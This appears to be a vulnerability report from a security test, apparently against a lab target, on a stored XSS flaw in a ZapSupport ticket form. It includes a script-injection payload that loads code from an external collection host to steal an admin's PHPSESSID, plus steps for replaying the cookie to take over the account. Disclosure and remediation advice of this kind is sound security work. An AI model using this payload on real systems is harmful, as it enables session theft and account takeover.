## Title
Stored XSS in ZapSupport Create Ticket Form Leads to Admin Session Hijacking and Account Takeover

## OWASP - Vulnerability
OWASP Top 10 2025 - A05 Injection

## Description
A Stored Cross-Site Scripting (`XSS`) vulnerability exists in the Create Ticket form at `https://contact.pwnedbox.site/`. User input submitted to the `Name`, `Subject` and `Description` fields is stored and rendered in the admin panel without context-aware output encoding. An unauthenticated attacker can submit an external script payload that fires when an administrator views the enquiry, capturing the admin's `PHPSESSID` and allowing full admin account takeover.

## Vulnerable Endpoint
`https://contact.pwnedbox.site/`

## Payload Used
```
  '"><script src=https://xss.report/c/cybrnoob></script>
```

## POC / Steps to Reproduce
1. Interact with the interface at `https://contact.pwnedbox.site/` and submit the payloads at the `Create Ticket` form as seen below.
    <img width="1920" height="1080" alt="SCR-20261130-trxi" src="https://github.com/user-attachments/assets/3a9ec306-474d-489e-8f95-c5fae8716c55" />

2. Login to the admin panel to view the submitted enquiry and see if the payload is reflected in the source code.
  - Here it can be seen that it reflects in thre input boxes.
    <img width="1920" height="1080" alt="SCR-20261130-tsbc" src="https://github.com/user-attachments/assets/caabe018-57bc-4f18-91ae-f64e706e1b74" />
    <img width="1920" height="1080" alt="SCR-20261130-tsdi" src="https://github.com/user-attachments/assets/e016d731-7dab-4182-8df5-fe81d24cf8d5" />

3. The payload includes a callback to the attacker controlled domain wherein the captured session content will be displayed.
    <img width="1920" height="1080" alt="SCR-20261130-tsko" src="https://github.com/user-attachments/assets/6dc88be8-09dc-4fce-8e18-7ca0325f1749" />

4. Using the `PHPSESSID` captured at the attacker controlled domain, try to login to the admin panel.
  - Here we open an incognito window and successfully login to the admin account using the captured cookie.
    <img width="1920" height="1080" alt="SCR-20261130-tsnq" src="https://github.com/user-attachments/assets/7d6c196c-5688-4c82-871d-2472ae5a3070" />
    <img width="1920" height="1080" alt="SCR-20261130-tsuc" src="https://github.com/user-attachments/assets/254e0c91-3aae-4a7d-9668-1ab256dc39b0" />

5. With the captured admin session, the attacker has full administrative access to the application, including viewing, modifying, or exfiltrating all stored content and any other data available to the admin role.

## Impact / Risk
1. An attacker can steal session cookies and impersonate any user who views the stored content.
2. Malicious script can display fake login forms, steal credentials, or perform administrative actions in the CMS origin.
3. The script can redirect users, alter page content, or perform actions on their behalf.

## Recommendation
1. Never trust any user input. Treat all parameters as untrusted.
2. Sanitize the input and remove HTML tags server-side instead of relying on a case-sensitive blocklist.
3. Apply context-aware HTML encoding on output so reflected input is rendered as text and never as executable markup.
4. For inline scripts, use JSON encoding plus HTML-safe escaping of <, >, &, ', and ".
5. Set the PHPSESSID cookie with HttpOnly, Secure, and SameSite=Strict/Lax so it cannot be read via JavaScript.
6. Use a vetted encoding library, add a restrictive Content Security Policy, and set HttpOnly and SameSite on session cookies as defense in depth.
